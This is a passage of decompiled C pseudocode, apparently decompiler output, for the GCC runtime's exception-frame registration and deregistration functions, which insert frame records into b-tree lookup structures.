  if (param_1 == (int *)0x0) {
    return;
  }
  if (*param_1 == 0) {
    return;
  }
  param_2[3] = param_1;
  *param_2 = 0xffffffff;
  param_2[1] = 0;
  param_2[2] = 0;
  param_2[4] = 0x1fe00000;
  puVar1 = PTR_version_lock_mutex_100bff74;
  btree_insert_isra_0(PTR_version_lock_mutex_100bff74 + 0x48,param_1,1,param_2);
  get_pc_range(param_2,&local_28);
  btree_insert_isra_0(puVar1 + 0x54,local_28,local_24 - local_28,param_2);
  return;
}

// ---- __register_frame @ 10078270 ----

void __register_frame(int *param_1)

{
  undefined *puVar1;
  undefined4 *puVar2;
  int local_28;
  int local_24;
  
  if (*param_1 == 0) {
    return;
  }
  puVar2 = (undefined4 *)malloc(0x18);
  puVar1 = PTR_version_lock_mutex_100bff74;
  puVar2[3] = param_1;
  *puVar2 = 0xffffffff;
  puVar2[4] = 0x1fe00000;
  puVar2[1] = 0;
  puVar2[2] = 0;
  btree_insert_isra_0(puVar1 + 0x48,param_1,1,puVar2);
  get_pc_range(puVar2,&local_28);
  btree_insert_isra_0(puVar1 + 0x54,local_28,local_24 - local_28,puVar2);
  return;
}

// ---- __register_frame_info_table_bases @ 10078330 ----

void __register_frame_info_table_bases
               (undefined4 param_1,undefined4 *param_2,undefined4 param_3,undefined4 param_4)

{
  undefined *puVar1;
  int local_28;
  int local_24;
  
  param_2[3] = param_1;
  param_2[1] = param_3;
  param_2[2] = param_4;
  *param_2 = 0xffffffff;
  param_2[4] = 0x5fe00000;
  puVar1 = PTR_version_lock_mutex_100bff74;
  btree_insert_isra_0(PTR_version_lock_mutex_100bff74 + 0x48,param_1,1,param_2);
  get_pc_range(param_2,&local_28);
  btree_insert_isra_0(puVar1 + 0x54,local_28,local_24 - local_28,param_2);
  return;
}

// ---- __register_frame_info_table @ 100783d0 ----

void __register_frame_info_table(undefined4 param_1,undefined4 *param_2)

{
  undefined *puVar1;
  int local_28;
  int local_24;
  
  param_2[3] = param_1;
  *param_2 = 0xffffffff;
  param_2[4] = 0x5fe00000;
  param_2[1] = 0;
  param_2[2] = 0;
  puVar1 = PTR_version_lock_mutex_100bff74;
  btree_insert_isra_0(PTR_version_lock_mutex_100bff74 + 0x48,param_1,1,param_2);
  get_pc_range(param_2,&local_28);
  btree_insert_isra_0(puVar1 + 0x54,local_28,local_24 - local_28,param_2);
  return;
}

// ---- __register_frame_table @ 10078470 ----

void __register_frame_table(undefined4 param_1)

{
  undefined *puVar1;
  undefined4 *puVar2;
  int local_28;
  int local_24;
  
  puVar2 = (undefined4 *)malloc(0x18);
  puVar1 = PTR_version_lock_mutex_100bff74;
  puVar2[3] = param_1;
  *puVar2 = 0xffffffff;
  puVar2[4] = 0x5fe00000;
  puVar2[1] = 0;
  puVar2[2] = 0;
  btree_insert_isra_0(puVar1 + 0x48,param_1,1,puVar2);
  get_pc_range(puVar2,&local_28);
  btree_insert_isra_0(puVar1 + 0x54,local_28,local_24 - local_28,puVar2);
  return;
}

// ---- __deregister_frame_info_bases @ 10078530 ----

undefined4 __deregister_frame_info_bases(int *param_1)

{
  undefined4 uVar1;
  
  if ((param_1 != (int *)0x0) && (*param_1 != 0)) {
    uVar1 = __deregister_frame_info_bases_part_0();
    return uVar1;
  }
  return 0;
}

// ---- __deregister_frame_info @ 10078560 ----

undefined4 __deregister_frame_info(int *param_1)

{
  undefined4 uVar1;
  
  if ((param_1 != (int *)0x0) && (*param_1 != 0)) {
    uVar1 = __deregister_frame_info_bases_part_0();
    return uVar1;
  }
  return 0;
}

// ---- __deregister_frame @ 10078590 ----

void __deregister_frame(int *param_1)

{
  void *__ptr;
  
  if (*param_1 == 0) {
    return;
  }
  __ptr = (void *)__deregister_frame_info_bases_part_0();
  free(__ptr);
  return;
}
